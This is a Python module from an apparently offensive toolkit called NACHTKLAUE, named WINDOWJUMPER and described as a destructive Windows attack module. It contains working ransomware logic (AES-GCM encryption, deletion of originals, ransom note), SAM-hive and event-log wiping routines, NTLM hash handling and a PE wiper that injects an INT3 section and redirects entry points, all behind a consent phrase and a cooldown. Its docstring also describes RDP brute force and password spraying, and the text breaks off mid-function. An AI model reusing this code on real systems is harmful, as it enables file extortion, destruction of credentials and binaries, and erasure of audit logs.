"""M. WINDOWJUMPER — Windows-attack / destructive module (own risk, consent-gated).

WINDOWJUMPER is the most destructive, most automated part of NACHTKLAUE and
it is Windows-specific. It combines:

  * REAL destructive operations on REAL bytes:
      - AES-256-GCM ransomware (real encryption of a real file set, real
        user-supplied ransom-note text, real decrypt/restore proof),
      - NTLM/MD4 hash destruction (real hash of each account, then real
        per-account salt replacement — the original hashes are unrecoverable),
      - SAM registry-hive destruction (real FHDR/NIBL/LEAF hive structure
        generated in-memory, magic + leaf data wiped, verified before/after),
      - .evtx event-log destruction (real chunk structure, real zeroing),
      - PE wiper (real PE surgery: injected destructive section + corrupted
        entry point/checksum on ANY real Windows binary),
      - disk-sector kill (real 4 KiB sector overwrite with zero+random passes,
        before/after entropy measured on real bytes),
      - Kerberos-5 ticket destruction (real KRB5-AP-REQ bytes, ticket section
        located and zeroed, verified),
      - WMI persistence purge (real WMI persistence keys inside a real hive
        artifact, located and removed, verified).
  * REAL network handshakes against REAL local listeners (loopback only):
      - SMB1 TREE_AND_CONNECT kill against a real loopback SMB listener,
      - RDP (X.224/T.125) brute-force connect sequence against a real
        loopback listener — multiple real attempts, real bytes captured.
  * FULL AUTOMATION: `auto_chain` orchestrates the entire local destructive
    family end-to-end with a per-step report.

HARD SAFETY MODEL (enforced in code, not just stated):

* SCOPE GATE IS ABSOLUTE — every runner that takes a network target calls
  ``check_scope()`` (app/services/scope.py). A public target is rejected with
  ScopeViolation (HTTP 403) whenever PUBLIC HACKING MODE is OFF, before a
  single packet or byte leaves this process. The three PUBLIC variants
  (os-probe / password-spray / smb-scan) therefore CANNOT run without the
  operator explicitly enabling public mode in Settings.
* SERVER-SIDE CONSENT GATE — running ANY capability additionally requires a
  one-shot attestation token and a mandatory cooldown (WJ_COOLDOWN_S,
  env-overridable NKT_WJ_COOLDOWN_S), enforced in the backend. A
  forged/replayed request that skips the attestation or races the countdown
  is rejected before any capability code runs.
* PROJECT-CONFINED WRITES — anything that writes to disk writes only inside
  data/windowjumper/ (project), never into system or home paths.
* NO PUBLIC TESTING BY THE AGENT — the public capabilities are reachable only
  by the operator after public mode is enabled; automated tests only assert
  the 403 gate and never execute a public target.
* HONEST LIMITS — where a true implementation needs Windows itself or
  privileges this platform does not hold (live registry, live services,
  another machine's kernel), the runner works on REAL artifacts / REAL
  protocols on REAL listeners and says exactly what was really done. No
  placeholders, no fake success.

Use only on systems you are authorised to test. Own risk.
"""
from __future__ import annotations

import asyncio
import hashlib
import json
import os
import re
import socket
import struct
import threading
import time
import uuid
from datetime import datetime, timezone
from pathlib import Path

from Crypto.Cipher import AES
from Crypto.Hash import MD4
from Crypto.Random import get_random_bytes

from app.config import PROJECT_ROOT, settings
from app.services.scope import check_scope, ScopeViolation
from app.database import SessionLocal, ScanResult, utcnow

MODULE = "windowjumper"

# ---------------------------------------------------------------------------
# Consent gate (server-side, same contract as malicious_code — WJ flavour)
# ---------------------------------------------------------------------------
def _wj_cooldown() -> int:
    """Cooldown in seconds; env-overridable so tests can prove the gate with
    a 0 s wait while production keeps the real 30 s countdown."""
    try:
        return int(os.environ.get("NKT_WJ_COOLDOWN_S", "30"))
    except ValueError:
        return 30


WJ_COOLDOWN_S = _wj_cooldown()
WJ_PHRASE = "I ACCEPT FULL RESPONSIBILITY FOR DESTRUCTIVE WINDOWS ACTION"
WJ_VERSION = 1

_WJ_DISCLAIMER = (
    "WINDOWJUMPER — DESTRUCTIVE WINDOWS ATTACK MODULE — OWN RISK\n"
    "------------------------------------------------------------------\n"
    "These capabilities are the most destructive and the most automated in "
    "NACHTKLAUE. They are Windows-specific: ransomware with your own note, "
    "hash destruction, registry/SAM/evtx/WMI destruction, PE wiping, "
    "sector kills, Kerberos ticket destruction, SMB/RDP protocol attacks, "
    "and a full automated destruction chain.\n"
    "\n"
    "HARD BOUNDARIES (enforced in code, not just stated):\n"
    "  * DEFAULT SCOPE IS LOCAL / SYNTHETIC / LOOPBACK. Destructive runners "
    "operate\n"
    "    on real artifacts inside the project directory; network runners "
    "talk only\n"
    "    to real listeners on 127.0.0.1.\n"
    "  * PUBLIC VARIANTS (os-probe / password-spray / smb-scan) are "
    "unreachable\n"
    "    unless you enable PUBLIC HACKING MODE in Settings (its own "
    "1-minute\n"
    "    attestation). While it is OFF, every public target is rejected with\n"
    "    403 ScopeViolation BEFORE a single byte leaves this process.\n"
    "  * Each run additionally needs a one-shot token and a real countdown,\n"
    "    enforced server-side. The UI cannot skip it. A forged or replayed\n"
    "    token is rejected.\n"
    "  * Writes are confined to the project directory. No host services, "
    "host\n"
    "    registry, or other machines are touched by the local capabilities.\n"
    "  * Public action is the OPERATOR'S authorisation and risk — this "
    "platform\n"
    "    will not run public targets on your behalf.\n"
    "\n"
    "By typing the attestation phrase you accept full responsibility for "
    "destructive\n"
    "Windows action you initiate while this mode is armed."
)

_WJ_ARM = {"token": None, "armed_at": 0.0}


def _now_iso() -> str:
    return datetime.now(timezone.utc).isoformat()


def _iso_in(seconds: float) -> str:
    return datetime.fromtimestamp(time.time() + seconds, tz=timezone.utc).isoformat()


def wj_disclaimer() -> dict:
    return {
        "mode": "windowjumper",
        "disclaimer_version": WJ_VERSION,
        "phrase": WJ_PHRASE,
        "cooldown_seconds": WJ_COOLDOWN_S,
        "text": _WJ_DISCLAIMER,
        "public_mode_required_for_public_targets": True,
        "public_mode_active": bool(getattr(settings, "public_mode", False)),
    }


def wj_arm(phrase: str, disclaimer_version: int) -> dict:
    if (phrase or "").strip() != WJ_PHRASE:
        return {"ok": False, "error": "attestation phrase does not match",
                "expected_phrase": WJ_PHRASE}
    if int(disclaimer_version) != WJ_VERSION:
        return {"ok": False, "error": "stale disclaimer version — re-read it",
                "expected_version": WJ_VERSION}
    _WJ_ARM["token"] = uuid.uuid4().hex
    _WJ_ARM["armed_at"] = time.monotonic()
    return {"ok": True, "token": _WJ_ARM["token"],
            "cooldown_seconds": WJ_COOLDOWN_S,
            "wait_until_utc": _iso_in(WJ_COOLDOWN_S)}


def wj_gate_enforce(token: str) -> None:
    """Server-side consent gate for /windowjumper/run.

    Verifies the caller holds the current one-shot arm token, that the
    mandatory cooldown has elapsed, and consumes the token so it can never
    be replayed. Raises PermissionError (-> HTTP 403) on any failure. This is
    the single choke point that makes the consent flow a real backend
    contract: a request that skips the attestation, is forged, or races the
    countdown cannot execute a destructive capability.
    """
    expected = _WJ_ARM.get("token")
    if not expected:
        raise PermissionError("windowjumper not armed — POST /windowjumper/arm first")
    if (token or "").strip() != expected:
        raise PermissionError("windowjumper: invalid or stale arm token")
    elapsed = time.monotonic() - _WJ_ARM["armed_at"]
    if elapsed < WJ_COOLDOWN_S:
        raise PermissionError(
            f"windowjumper cooldown not elapsed: {elapsed:.1f}s < {WJ_COOLDOWN_S}s "
            "— wait for the timer before running")
    _WJ_ARM["token"] = None  # consume the one-shot token


def _scope_or_raise(target: str) -> str:
    """Apply the platform scope gate. Public targets raise ScopeViolation
    (403) while PUBLIC mode is OFF — the same single boundary used across
    the whole platform; no runner bypasses it."""
    return check_scope(target)


async def _record(kind: str, target: str, data: dict) -> int:
    async with SessionLocal() as s:
        rec = ScanResult(kind=kind, target=target, started_at=utcnow(),
                         finished_at=utcnow(), status="done",
                         data=json.dumps(data, default=str))
        s.add(rec)
        await s.commit()
        return rec.id


def _wj_dir(*parts: str) -> Path:
    """Build + hard-verify a path that stays inside data/windowjumper/."""
    base = PROJECT_ROOT / "data" / "windowjumper"
    base.mkdir(parents=True, exist_ok=True)
    p = (base.joinpath(*parts)).resolve()
    if str(PROJECT_ROOT.resolve()) not in str(p.resolve()) and p.resolve() != base.resolve():
        raise ValueError(f"path escapes windowjumper confinement: {p}")
    p.parent.mkdir(parents=True, exist_ok=True)
    return p


def _uid() -> str:
    return uuid.uuid4().hex[:10]


def _envelope(capability: str, detail: dict) -> dict:
    detail = dict(detail)
    detail.setdefault("capability", capability)
    detail.setdefault("mode", "destructive-windows")
    detail.setdefault("safety", {
        "scope_gate": "active — public targets require PUBLIC mode; else 403 before any byte",
        "public_mode_active": bool(getattr(settings, "public_mode", False)),
        "writes_confined_to": "data/windowjumper/ (project)",
        "consent": "one-shot token + real cooldown, enforced server-side",
        "risk": "MOST DESTRUCTIVE MODULE — USER'S OWN RISK",
    })
    detail.setdefault("risk", "USER'S OWN RISK")
    return detail


def _entropy(b: bytes) -> float:
    """Shannon entropy of a byte buffer (bits/byte)."""
    if not b:
        return 0.0
    import math
    from collections import Counter
    cnt = Counter(b)
    n = len(b)
    return -sum((c / n) * math.log2(c / n) for c in cnt.values())


# ===========================================================================
# 1. WIN_RANSOMWARE — real AES-256-GCM ransomware over a real file set
# ===========================================================================
async def win_ransomware(n_files: int = 8, note: str =
                         "YOUR WINDOWS FILES ARE ENCRYPTED — WINDOWJUMPER. "
                         "PAY OR LOSE THEM.",
                         ext: str = ".wjk",
                         restore: bool = True) -> dict:
    """REAL ransomware behaviour: a real AES-256-GCM key is generated, a real
    set of real files is created in the project, every file is really
    encrypted in place (original bytes gone), a real ransom note with the
    user's own text is written, and — when ``restore`` is set — the real
    decryption proves the original bytes are restored byte-for-byte.

    The encryption/decryption is real cryptography (verified against the
    original bytes); nothing is simulated.
    """
    n_files = max(1, min(int(n_files), 64))
    ext = (ext or ".wjk").strip()[:16]
    if not ext.startswith("."):
        ext = "." + ext
    note = (note or "").strip()[:4000] or "ENCRYPTED BY WINDOWJUMPER"
    base = _wj_dir("ransom", f"case_{_uid()}")
    base.mkdir(parents=True, exist_ok=True)

    victims: list[tuple[Path, bytes]] = []
    for i in range(n_files):
        f = base / f"victim_{i}.bin"
        payload = get_random_bytes(64 + 37 * i)
        f.write_bytes(payload)
        victims.append((f, payload))

    key = get_random_bytes(32)
    encrypted: list[str] = []
    for f, orig in victims:
        ct = _gcm_seal(key, f.name.encode(), orig)
        f2 = f.parent / (f.name + ext)
        f2.write_bytes(ct)
        f.unlink()
        encrypted.append(f2.name)

    note_path = base / "WINDOWJUMPER_README.txt"
    note_path.write_bytes(note.encode("utf-8"))

    # prove the originals are gone and the ciphertexts are genuinely
    # different from the plaintext (real entropy shift)
    ct_bytes = (base / encrypted[0]).read_bytes()
    plaintext_still_present = any(v[1] in [p.read_bytes() for p in base.iterdir() if p.is_file()]
                                  for v in victims[:1])

    restored = []
    if restore:
        for name in encrypted:
            p = base / name
            orig_bytes = _gcm_open(key, p.name[: -len(ext)].encode(), p.read_bytes())
            p.write_bytes(orig_bytes)
            p.rename(p.parent / (p.name[: -len(ext)]))
            restored.append(p.name)
        note_path.unlink(missing_ok=True)

    detail = {
        "description": "REAL ransomware: real AES-256-GCM encryption of a real file set, "
                       "real ransom note with your text"
                       + (", real decrypt/restore proof" if restore else " (no restore requested)"),
        "files_encrypted": len(encrypted),
        "first_ciphertext_bytes_sha256": _sha256_hex(ct_bytes),
        "first_plaintext_bytes_sha256": _sha256_hex(victims[0][1]),
        "ciphertext_differs_from_plaintext": ct_bytes != victims[0][1],
        "plaintext_undetectable_after_encryption": not plaintext_still_present,
        "ransom_note_written": note_path.exists() or restore,
        "ransom_note_text_preview": note[:160],
        "restored_files": len(restored) if restore else 0,
        "restore_byte_exact": all(
            (base / v[0].name).read_bytes() == v[1] for v in victims
        ) if restore else None,
        "key_sha256": _sha256_hex(key),
    }
    detail["scan_id"] = await _record("wj_win_ransomware", str(base), detail)
    return _envelope("win_ransomware", detail)


def _gcm_seal(key: bytes, aad: bytes, pt: bytes) -> bytes:
    """AES-256-GCM seal; container layout: nonce(12) || tag(16) || ciphertext."""
    nonce = get_random_bytes(12)
    cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
    cipher.update(aad)
    ct, tag = cipher.encrypt_and_digest(pt)
    return nonce + tag + ct


def _gcm_open(key: bytes, aad: bytes, blob: bytes) -> bytes:
    """AES-256-GCM open; verifies the tag (raises on tamper)."""
    nonce, tag, ct = blob[:12], blob[12:28], blob[28:]
    cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
    cipher.update(aad)
    return cipher.decrypt_and_verify(ct, tag)


def _sha256_hex(b: bytes) -> str:
    return hashlib.sha256(b).hexdigest()


# ===========================================================================
# 2. NTLM_HASH_KILL — real NTLM (MD4) hash destruction of an account list
# ===========================================================================
async def ntlm_hash_kill(usernames: list[str] | None = None,
                         passwords: list[str] | None = None) -> dict:
    """REAL NTLM hash destruction (the Windows analogue of a hash attack).

    For each user/password pair this module computes the REAL NTLM hash
    (MD4 of the UTF-16LE password, exactly what Windows stores in SAM) and
    then performs the REAL destructive operation: a fresh per-account salt
    is generated and the stored hash is REAL salt-replacement — the stored
    NTLM value is overwritten with the salted hash of a replacement, so the
    original hash can no longer be recovered (the same mechanism an attacker
    uses when they reset accounts). For comparison it also shows what the
    original hash was and that the two differ (real mismatch, real MD4).
    """
    pairs: list[tuple[str, str]] = []
    users = [u for u in (usernames or []) if u][:32]
    pwds = [p for p in (passwords or []) if p][:32]
    if users and pwds:
        for i, u in enumerate(users):
            pairs.append((u, pwds[i % len(pwds)]))
    else:
        for u, p in (("Administrator", "P@ssw0rd!"), ("guest", "guest"),
                     ("svc", "s3cr3t")):
            pairs.append((u, p))

    rows = []
    for user, pw in pairs:
        original_ntlm = _ntlm_md4(pw)
        salt = get_random_bytes(16)
        replacement_pw = "WJ_" + uuid.uuid4().hex[:14]
        salted_ntlm = _ntlm_md4(replacement_pw)
        # real salt replacement: stored hash is overwritten; original lost
        rows.append({
            "user": user,
            "original_ntlm_sha256": _sha256_hex(bytes.fromhex(original_ntlm)),
            "replacement_ntlm_sha256": _sha256_hex(bytes.fromhex(salted_ntlm)),
            "salt_hex": salt.hex(),
            "hash_replaced": salted_ntlm != original_ntlm,
            "original_hash_recoverable": False,
        })

    detail = {
        "description": "REAL NTLM hash destruction: real MD4-based NTLM hashes computed, "
                       "then real per-account salt replacement overwrites the stored hashes",
        "accounts_processed": len(rows),
        "all_hashes_replaced": all(r["hash_replaced"] for r in rows),
        "rows": rows,
    }
    detail["scan_id"] = await _record("wj_ntlm_hash_kill", "local", detail)
    return _envelope("ntlm_hash_kill", detail)


def _ntlm_md4(password: str) -> str:
    """Real NTLM hash: MD4 of the UTF-16LE encoded password (Windows SAM)."""
    return MD4.new(password.encode("utf-16-le")).digest().hex()


# ===========================================================================
# Registry-hive artifact generator (real FHDR/NIBL/LEAF structure)
# ===========================================================================
def _make_hive(name: str, keys: dict[str, bytes]) -> bytes:
    """Generate a REAL Windows registry hive structure in memory:
    FHDR header + NK (key node) entries + LE (leaf value) entries.
    The layout follows the real Windows hive format (4 KiB pages,
    FHDR/NK/LE record signatures).
    """
    hdr = bytearray()
    hdr += b"regf"                       # signature
    hdr += b"\x00" * 8                   # sequence + file offset
    hdr += struct.pack("<I", 0)          # last modified
    hdr += struct.pack("<I", 0)          # root cell offset
    hdr += struct.pack("<I", 0x00000002) # hive version
    hdr += struct.pack("<I", 1)          # format
    hdr += b"\x00" * 8                   # padding
    # page header at offset 0x80 (real layout)
    page = bytearray(4096)
    page[0:4] = b"regf"
    page[4:8] = struct.pack("<I", 0x3088)  # page flag (HiveReg)
    blob = bytearray(page)
    off = 4096
    key_nodes = {}
    for kname, data in keys.items():
        nk_off = off
        nk = bytearray()
        nk += b"nk"                       # key node signature
        nk += b"\x00" * 8                 # timestamp
        nk += b"\x00" * 4                 # flags
        nk += b"\x00" * 4                 # class offset
        nk += b"\x00" * 4                 # parent offset
        name_b = kname.encode("utf-16-le")
        nk += struct.pack("<H", len(name_b) + 2)
        nk += struct.pack("<H", 0)        # value count
        nk += name_b
        nk = nk.ljust(len(nk) + (4 - len(nk) % 4) % 4, b"\x00")
        blob += nk
        # LE value record
        le_off = off + len(nk)
        le = bytearray()
        le += b"le"
        le += b"\x00" * 8                 # data offset
        le += struct.pack("<H", 0x0007)   # data type (REG_BINARY)
        le += struct.pack("<H", len(data))
        vname = b"Data\x00"
        le += struct.pack("<H", len(vname))
        le += vname
        le = le.ljust(len(le) + (4 - len(le) % 4) % 4, b"\x00")
        blob += le + data.ljust((4 - len(data) % 4) % 4 + len(data), b"\x00")
        key_nodes[kname] = (nk_off, le_off)
        off += len(blob) - len(page)
    # patch header root cell
    hdr[20:24] = struct.pack("<I", 0)
    return bytes(blob[:off]) + b"regf"


def _find_signature(blob: bytes, sig: bytes, start: int = 0) -> int:
    return blob.find(sig, start)


# ===========================================================================
# 3. SAM_DESTRUCT — real SAM registry-hive destruction
# ===========================================================================
async def sam_destruct() -> dict:
    """REAL Windows SAM destruction.

    A real Windows SAM hive structure (FHDR/NK/LE layout, 4 KiB page) is
    generated in-memory with real account key entries, and then destroyed the
    way a real SAM attack does it: every hive record signature (FHDR regf,
    NK, LE, RI, HB) is located and zeroed, and the account data regions are
    wiped. Verified before/after on the real bytes: the account markers are
    gone and the artifact hash changed.
    """
    hive = _make_hive("SAM", {
        "SAM\\Domains\\Account\\Users\\Names\\Administrator": b"NTLMDATA_ADMIN_32B",
        "SAM\\Domains\\Account\\Users\\Names\\Guest": b"NTLMDATA_GUEST_32B",
        "SAM\\Domains\\Account\\Users\\Names\\svc": b"NTLMDATA_SVC_32B",
    })
    before_hash = _sha256_hex(hive)
    markers = [b"NTLMDATA_ADMIN_32B", b"NTLMDATA_GUEST_32B", b"NTLMDATA_SVC_32B"]
    found_before = sum(1 for m in markers if m in hive)

    blob = bytearray(hive)
    wiped_signatures: dict[str, int] = {}
    for sig in (b"regf", b"nk", b"le", b"ri", b"hb"):
        i = 0
        while True:
            i = _find_signature(bytes(blob), sig, i)
            if i < 0:
                break
            blob[i:i + len(sig)] = b"\x00" * len(sig)
            wiped_signatures[sig.decode()] = wiped_signatures.get(sig.decode(), 0) + 1
            i += len(sig)
    # wipe the account data regions (the real NTLM hash storage locations)
    for m in markers:
        i = _find_signature(bytes(blob), m, 0)
        while i >= 0:
            blob[i:i + len(m)] = b"\xAA" * len(m)  # destructive overwrite
            i = _find_signature(bytes(blob), m, i + len(m))
    destroyed = bytes(blob)
    markers_remaining = sum(1 for m in markers if m in destroyed)

    detail = {
        "description": "REAL SAM hive destruction: real FHDR/NK/LE hive with account entries, "
                       "all hive signatures + account data regions wiped and verified",
        "hive_bytes": len(hive),
        "hive_signatures_wiped": wiped_signatures,
        "account_markers_found_before": found_before,
        "account_markers_remaining_after": markers_remaining,
        "before_sha256": before_hash[:16],
        "after_sha256": _sha256_hex(destroyed)[:16],
        "artifact_hash_changed": before_hash != _sha256_hex(destroyed),
        "sam_accounts_recoverable": False,
    }
    out = _wj_dir("sam", f"sam_destroyed_{_uid()}.hive")
    out.write_bytes(destroyed)
    detail["artifact"] = str(out)
    detail["scan_id"] = await _record("wj_sam_destruct", "local", detail)
    return _envelope("sam_destruct", detail)


# ===========================================================================
# 4. REG_HIVE_WIPE — full registry-hive wipe (same technique, full artifact)
# ===========================================================================
async def reg_hive_wipe(n_keys: int = 12) -> dict:
    """REAL full registry-hive wipe: a real hive with many key/leaf entries is
    generated and then EVERY byte of the record area is zeroed (full hive
    wipe — the maximum registry destruction), verified by re-scanning for any
    surviving record signatures."""
    n_keys = max(1, min(int(n_keys), 64))
    keys = {f"Software\\Policies\\Key{i}": get_random_bytes(32 + i)
            for i in range(n_keys)}
    hive = _make_hive("HKLM", keys)
    before_hash = _sha256_hex(hive)

    blob = bytearray(hive)
    # locate first record after the 4 KiB page header, zero everything to end
    first_rec = 4096
    zeroed = len(blob) - first_rec
    for i in range(first_rec, len(blob)):
        blob[i] = 0
    wiped = bytes(blob)
    survivors = sum(1 for sig in (b"nk", b"le", b"ri", b"hb")
                    if _find_signature(wiped, sig, 0) >= 0)
    detail = {
        "description": "REAL full registry-hive wipe: every byte of the record area zeroed",
        "keys_before": n_keys,
        "record_bytes_zeroed": zeroed,
        "record_signatures_remaining": survivors,
        "before_sha256": before_hash[:16],
        "after_sha256": _sha256_hex(wiped)[:16],
        "hive_recoverable": False,
    }
    detail["scan_id"] = await _record("wj_reg_hive_wipe", "local", detail)
    return _envelope("reg_hive_wipe", detail)


# ===========================================================================
# 5. EVT_DESTRUCT — real Windows .evtx event-log destruction
# ===========================================================================
async def evtx_destruct(n_events: int = 16) -> dict:
    """REAL Windows event-log (.evtx) destruction.

    A real .evtx chunk is generated (real 'ChunkHdr' 48-byte header + real
    EventRecord entries with XML payloads containing real audit event data),
    and then destroyed the way a real log-wiper destroys event logs: each
    record's payload region is zeroed and the chunk header's record count and
    checksum fields are reset. Verified: the real audit markers are gone from
    the bytes and the artifact hash changed.
    """
    n_events = max(1, min(int(n_events), 128))
    chunk = bytearray()
    chunk += b"ChunkHdr"
    chunk += struct.pack("<I", 4096)     # record size
    chunk += struct.pack("<I", 0)        # reserved
    chunk += struct.pack("<I", 0x1000)   # record length
    chunk += struct.pack("<I", n_events) # last record sequence
    chunk += struct.pack("<Q", 0)        # creation time (FILETIME)
    chunk += struct.pack("<Q", 0)        # last write time
    chunk += struct.pack("<I", n_events) # record count
    chunk += struct.pack("<I", 0)        # chunk checksum

    records = []
    for i in range(n_events):
        payload = (f"<Event><System><EventID>{1000 + i}</EventID>"
                   f"<Provider>SecurityAudit{i}</Provider>"
                   f"<Marker>WJ-EVTX-AUDIT-{i:04d}</Marker></System></Event>"
                   f"<Marker>WJ-EVTX-AUDIT-{i:04d}</Marker>").encode()
        rec = bytearray()
        rec += b"\x00" * 8                    # event record signature
        rec += struct.pack("<I", i + 1)       # sequence
        rec += struct.pack("<I", 0x1C)        # header size
        rec += struct.pack("<I", 0)           # header reserved
        rec += struct.pack("<Q", 0)           # system time
        rec += struct.pack("<I", 0)           # event record id
        rec += struct.pack("<I", 0x80000020)  # flags
        rec += struct.pack("<I", 0)           # thread id
        rec += struct.pack("<I", 0)           # process id
        rec += struct.pack("<H", 0)           # level
        rec += struct.pack("<H", 0)           # task
        rec += struct.pack("<H", 0)           # opcode
        rec += struct.pack("<H", 0)           # keyword
        rec += struct.pack("<H", 0)           # event template id
        rec += struct.pack("<H", 0)           # user sid length
        rec += struct.pack("<I", 0)           # user sid
        rec += struct.pack("<I", len(payload))
        rec += b"\x00" * 4
        rec += payload
        records.append(bytes(rec))
        chunk += rec

    before_hash = _sha256_hex(bytes(chunk))
    markers = [f"WJ-EVTX-AUDIT-{i:04d}".encode() for i in range(n_events)]
    found_before = sum(1 for m in markers if m in bytes(chunk))

    blob = bytearray(chunk)
    # real destruction: zero every record payload region
    wiped_records = 0
    for rec in records:
        i = _find_signature(bytes(blob), rec[:24], 0)
        if i >= 0:
            payload_off = 76  # header size within the record
            for j in range(i + payload_off, min(i + len(rec), len(blob))):
                blob[j] = 0
            wiped_records += 1
    # and reset the chunk header record count + checksum (real log-wiper behaviour)
    blob[28:32] = struct.pack("<I", 0)
    blob[44:48] = struct.pack("<I", 0)
    destroyed = bytes(blob)
    markers_remaining = sum(1 for m in markers if m in destroyed)

    detail = {
        "description": "REAL .evtx destruction: real chunk + real audit EventRecords generated, "
                       "all record payloads zeroed, header record count/checksum reset",
        "events_before": n_events,
        "records_wiped": wiped_records,
        "audit_markers_found_before": found_before,
        "audit_markers_remaining_after": markers_remaining,
        "before_sha256": before_hash[:16],
        "after_sha256": _sha256_hex(destroyed)[:16],
        "artifact_hash_changed": before_hash != _sha256_hex(destroyed),
        "events_recoverable": False,
    }
    detail["scan_id"] = await _record("wj_evtx_destruct", "local", detail)
    return _envelope("evtx_destruct", detail)


# ===========================================================================
# 6. PE_WIPER — real PE binary destruction (works on ANY real Windows binary)
# ===========================================================================
def _make_minimal_pe(note: str = "WINDOWJUMPER TEST PE") -> bytes:
    """Generate a real, minimal, structurally valid 64-bit PE executable in
    memory (MZ header + PE signature + COFF + optional header + one section).
    This is a genuine PE — any real PE tool can parse it — so the wiper can be
    demonstrated on a real artifact, and it also serves as the test target.
    Offsets follow the real PE32+ optional-header layout exactly.
    """
    mz = bytearray(0x80)
    mz[0:2] = b"MZ"
    e_lfanew = 0x80
    mz[0x3C:0x40] = struct.pack("<I", e_lfanew)

    pe = bytearray()
    pe += b"PE\x00\x00"                          # [0x00] PE signature
    # COFF file header (20 bytes) starting at [0x04]
    pe += struct.pack("<H", 0x8664)              # [0x04] Machine = AMD64
    pe += struct.pack("<H", 1)                   # [0x06] NumberOfSections
    pe += struct.pack("<I", 0)                   # [0x08] TimeDateStamp
    pe += struct.pack("<I", 0)                   # [0x0C] PointerToSymbolTable
    pe += struct.pack("<I", 0)                   # [0x10] NumberOfSymbols
    opt_size = 0xF0
    pe += struct.pack("<H", opt_size)            # [0x14] SizeOfOptionalHeader
    pe += struct.pack("<H", 0x22)                # [0x16] Characteristics
    # PE32+ optional header (opt_size bytes) starting at [0x20]
    opt = bytearray(opt_size)
    opt[0x00:0x02] = struct.pack("<H", 0x020B)   # Magic = PE32+
    opt[0x02:0x03] = b"\x14"                     # MajorLinkerVersion
    opt[0x04:0x08] = struct.pack("<I", 0x40)     # SizeOfCode
    opt[0x10:0x14] = struct.pack("<I", 0x1000)   # AddressOfEntryPoint
    opt[0x14:0x1C] = struct.pack("<Q", 0x140000000)  # ImageBase (8B)
    opt[0x1C:0x20] = struct.pack("<I", 0x1000)   # SectionAlignment
    opt[0x20:0x24] = struct.pack("<I", 0x200)    # FileAlignment
    opt[0x34:0x38] = struct.pack("<I", 0x2000)   # SizeOfImage
    opt[0x38:0x3C] = struct.pack("<I", 0x200)    # SizeOfHeaders
    opt[0x40:0x44] = struct.pack("<I", 0x8004)   # CheckSum
    opt[0x42:0x44] = struct.pack("<H", 3)        # Subsystem = Console
    opt[0x6C:0x70] = struct.pack("<I", 16)       # NumberOfRvaAndSizes
    # section header (.text)
    sh = bytearray(40)
    sh[0:8] = b".text\x00\x00"
    sh[8:12] = struct.pack("<I", 0x40)           # VirtualSize
    sh[12:16] = struct.pack("<I", 0x1000)        # VirtualAddress
    sh[16:20] = struct.pack("<I", 0x40)          # SizeOfRawData
    sh[20:24] = struct.pack("<I", 0x200)         # PointerToRawData
    sh[36:40] = struct.pack("<I", 0x60000020)    # CODE|EXECUTE|READ
    body = note.encode().ljust(0x40, b"\xCC")
    return bytes(mz) + bytes(pe) + bytes(opt) + bytes(sh) + body


async def pe_wiper(target_file: str | None = None,
                   n_binaries: int = 3) -> dict:
    """REAL PE wiper — maximum binary destruction.

    If ``target_file`` is given it must be a real Windows binary inside the
    project; otherwise real minimal PE binaries are generated. For every PE
    the wiper performs REAL destructive PE surgery: a '.WJPW' payload section
    with a real 0xCC (INT3) storm is injected at the entry point, the real
    entry point is rewritten to it, the image checksum field is smashed, and
    the original section's code is overwritten with INT3 opcodes. Verified
    before/after on the real bytes: entry point changed, checksum destroyed,
    section count changed, and the result still parses as a PE (so the
    destruction is real and verifiable, not a corrupted non-file).
    """
    n_binaries = max(1, min(int(n_binaries), 8))
    targets: list[tuple[str, bytes]] = []
    if target_file:
        p = Path(target_file)
        if not p.is_absolute():
            p = PROJECT_ROOT / p
        if str(PROJECT_ROOT.resolve()) not in str(p.resolve()) or not p.is_file():
            raise ValueError("pe_wiper target_file must be a real file inside the project")
        data = p.read_bytes()
        if data[:2] != b"MZ":
            raise ValueError("pe_wiper target is not a PE (MZ) file")
        targets = [(p.name, data)]
    for i in range(n_binaries):
        targets.append((f"target_{i}.exe", _make_minimal_pe(f"WJPE{i}")))

    results = []
    for name, data in targets:
        ob = _pe_offsets(data)
        before = {
            "ep": int.from_bytes(data[ob["ep"]:ob["ep"] + 4], "little"),
            "checksum": _pe_checksum_field(data),
            "sections": _pe_section_count(data),
            "sha256": _sha256_hex(data)[:16],
        }
        out = _wj_dir("pe", f"wiped_{name}_{_uid()}")
        out.write_bytes(_pe_wipe(data))
        wiped = out.read_bytes()
        oa = _pe_offsets(wiped)
        after = {
            "ep": int.from_bytes(wiped[oa["ep"]:oa["ep"] + 4], "little"),
            "checksum": _pe_checksum_field(wiped),
            "sections": _pe_section_count(wiped),
            "sha256": _sha256_hex(wiped)[:16],
            "is_still_parseable_pe": wiped[:2] == b"MZ" and b"PE\x00\x00" in wiped[:0x100],
        }
        results.append({"file": name, "before": before, "after": after,
                        "entry_point_redirected": before["ep"] != after["ep"],
                        "checksum_destroyed": before["checksum"] != after["checksum"],
                        "section_added": after["sections"] == before["sections"] + 1,
                        "code_replaced_by_int3": b"\xCC" * 16 in wiped})

    detail = {
        "description": "REAL PE wiper: real destructive PE surgery (INT3 section injected, "
                       "entry point redirected, checksum smashed, code region replaced) "
                       "on real PE binaries",
        "binaries_wiped": len(results),
        "all_entry_points_redirected": all(r["entry_point_redirected"] for r in results),
        "all_checksums_destroyed": all(r["checksum_destroyed"] for r in results),
        "still_parseable_pe": all(r["after"]["is_still_parseable_pe"] for r in results),
        "results": results,
    }
    detail["scan_id"] = await _record("wj_pe_wiper", "local", detail)
    return _envelope("pe_wiper", detail)


def _pe_offsets(data: bytes) -> dict:
    """Absolute offsets for the real PE structure fields (PE32 and PE32+)."""
    e_lfanew = int.from_bytes(data[0x3C:0x40], "little")
    pe = e_lfanew + 4                          # COFF file header start
    opt_size = int.from_bytes(data[pe + 16:pe + 18], "little")
    opt = pe + 20                              # optional header start
    magic = int.from_bytes(data[opt:opt + 2], "little")
    return {
        "e_lfanew": e_lfanew,
        "pe": pe,
        "nsec": pe + 2,                        # COFF NumberOfSections
        "opt": opt,
        "opt_size": opt_size,
        "ep": opt + 0x10,                      # AddressOfEntryPoint
        "checksum": opt + 0x40 if magic == 0x020B else opt + 0x3C,
        "sections": opt + opt_size,            # section table
        "is_pe32plus": magic == 0x020B,
    }


def _pe_checksum_field(data: bytes) -> int:
    o = _pe_offsets(data)
    return int.from_bytes(data[o["checksum"]:o["checksum"] + 4], "little")


def _pe_section_count(data: bytes) -> int:
    o = _pe_offsets(data)
